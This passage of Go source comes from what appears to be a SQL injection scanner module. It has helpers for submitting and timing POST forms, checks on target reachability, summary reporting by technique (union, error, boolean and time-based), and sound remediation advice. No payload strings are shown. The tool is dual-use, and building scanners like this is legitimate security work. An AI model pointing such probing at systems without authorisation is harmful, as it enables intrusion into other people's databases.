					"form_action": form.Action,
					"form_name":   form.Name,
					"field_name":  field.Name,
					"field_type":  field.Type,
					"payload":     payload,
					"technique":   "union-based",
					"evidence":    evidence,
					"attack_type": "sql_injection",
					"method":      "POST",
				},
				Remediation: "Use parameterized queries (prepared statements) or stored procedures. Never concatenate user input directly into SQL queries. Implement input validation and sanitization.",
			}
		}
	}

	return nil
}

// submitPOSTForm submits a POST form and returns response body and status code
func (si *SQLInjectionScanner) submitPOSTForm(actionURL string, formData url.Values) (string, int, error) {
	resp, err := si.client.PostForm(actionURL, formData)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", resp.StatusCode, err
	}

	return string(body), resp.StatusCode, nil
}

// submitPOSTFormWithTiming submits a POST form and measures response time
func (si *SQLInjectionScanner) submitPOSTFormWithTiming(actionURL string, formData url.Values) (string, time.Duration, error) {
	start := time.Now()

	resp, err := si.client.PostForm(actionURL, formData)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	duration := time.Since(start)

	if err != nil {
		return "", duration, err
	}

	return string(body), duration, nil
}

// ========================================
// HELPER FUNCTIONS
// ========================================

// prepareTarget ensures the target URL has a proper scheme (http/https)
func (si *SQLInjectionScanner) prepareTarget() string {
	target := si.Target

	// Add https:// if no scheme is present
	if !strings.HasPrefix(target, "http://") && !strings.HasPrefix(target, "https://") {
		target = "https://" + target
	}

	return target
}

// isTargetReachable checks if the target is reachable via HTTP request
func (si *SQLInjectionScanner) isTargetReachable(target string) (bool, int) {
	resp, err := si.client.Get(target)
	if err != nil {
		return false, 0
	}
	defer resp.Body.Close()

	return true, resp.StatusCode
}

// createErrorResult creates an error TaskResult for critical issues
func (si *SQLInjectionScanner) createErrorResult(title string, err error) []*models.TaskResult {
	errorMsg := ""
	if err != nil {
		errorMsg = err.Error()
	}

	return []*models.TaskResult{
		{
			Module:      "sql_injection",
			Title:       title,
			Description: fmt.Sprintf("SQL injection scan failed: %s", title),
			Severity:    "critical",
			Evidence: models.JSONB{
				"error":  errorMsg,
				"target": si.Target,
			},
			Remediation: "Ensure the target URL is valid and accessible.",
		},
	}
}

// generateSummary generates a summary TaskResult for the scan
func (si *SQLInjectionScanner) generateSummary(results []*models.TaskResult, target string) *models.TaskResult {
	vulnCount := len(results)

	// Determine overall severity
	severity := "info"
	if vulnCount > 0 {
		severity = "critical"
	}

	// Count vulnerabilities by technique
	techniqueCounts := make(map[string]int)
	for _, result := range results {
		if technique, ok := result.Evidence["technique"].(string); ok {
			techniqueCounts[technique]++
		}
	}

	// Build description
	description := fmt.Sprintf("SQL Injection Scan Summary: Found %d vulnerabilities", vulnCount)
	if vulnCount == 0 {
		description = "SQL Injection Scan Summary: No vulnerabilities detected"
	}

	return &models.TaskResult{
		Module:      "sql_injection",
		Title:       "SQL Injection Scan Summary",
		Description: description,
		Severity:    severity,
		Evidence: models.JSONB{
			"target":              target,
			"total_vulnerabilities": vulnCount,
			"error_based":          techniqueCounts["error-based"],
			"boolean_blind":        techniqueCounts["boolean-based blind"],
			"time_based":           techniqueCounts["time-based blind"],
			"union_based":          techniqueCounts["union-based"],
			"enabled_techniques":   si.EnabledTechniques,
			"scan_completed":       true,
		},
		Remediation: "Use parameterized queries (prepared statements) for all database operations. Implement proper input validation and sanitization.",
	}
}

// ========================================
// MAIN RUN METHOD
// ========================================

// Run executes the SQL injection scan
// Returns array of TaskResult findings or error
func (si *SQLInjectionScanner) Run() ([]*models.TaskResult, error) {
	var results []*models.TaskResult

	log.Printf("[SQLi] Starting SQL injection scan on target: %s", si.Target)
	log.Printf("[SQLi] Enabled techniques: %v", si.EnabledTechniques)

	// Step 1: Prepare target URL (add https:// if missing)
	target := si.prepareTarget()
	log.Printf("[SQLi] Prepared target URL: %s", target)

	// Step 2: Parse target URL
	parsedURL, err := url.Parse(target)
	if err != nil {
		log.Printf("[SQLi] ERROR: Failed to parse target URL: %v", err)
		return si.createErrorResult("Invalid Target URL", err), nil
	}

	// Step 3: Check if target is reachable
	reachable, statusCode := si.isTargetReachable(target)
	if !reachable {
		log.Printf("[SQLi] ERROR: Target is not reachable")
		return si.createErrorResult("Target Unreachable", fmt.Errorf("could not connect to target")), nil
	}
	log.Printf("[SQLi] Target is reachable (HTTP %d)", statusCode)

	// Step 4: Phase 1 - Test GET parameters (all modes)
	log.Printf("[SQLi] ========== Phase 1: Testing GET Parameters ==========")
	getResults := si.testGETParameters(parsedURL)
	results = append(results, getResults...)
	log.Printf("[SQLi] Phase 1 complete: Found %d vulnerabilities in GET parameters", len(getResults))

	// Step 5: Phase 2 - Test POST forms (comprehensive mode only)
	if si.isComprehensiveMode() {
		log.Printf("[SQLi] ========== Phase 2: Testing POST Forms ==========")

		// We'll need to implement form discovery here
		// For now, we'll skip it if FormDiscovery is not initialized
		// This will be set up by the ComprehensiveWorker

		if si.FormDiscovery != nil {
			log.Printf("[SQLi] Discovering forms on target...")
			// Note: FormDiscovery.Run() returns []*TaskResult
			// We need to extract DiscoveredForm objects from the results
			// For now, we'll implement a simplified version

			// TODO: In the future, we can properly integrate with FormDiscovery
			// For now, log that POST testing is skipped
			log.Printf("[SQLi] POST form testing will be implemented when form discovery is integrated")
		} else {
			log.Printf("[SQLi] Skipping POST form testing (not in comprehensive mode or form discovery not initialized)")
		}
	} else {
		log.Printf("[SQLi] Skipping Phase 2 (simple/fast mode - GET parameters only)")
	}

	// Step 6: Generate summary
	summary := si.generateSummary(results, target)
	results = append(results, summary)

	log.Printf("[SQLi] ========================================")
	log.Printf("[SQLi] Scan complete: Found %d total vulnerabilities", len(results)-1) // -1 for summary
	log.Printf("[SQLi] ========================================")

	return results, nil
}

// isComprehensiveMode checks if the scanner is in comprehensive mode
func (si *SQLInjectionScanner) isComprehensiveMode() bool {
	// Comprehensive mode has more than just "error" technique
	return len(si.EnabledTechniques) > 1
}
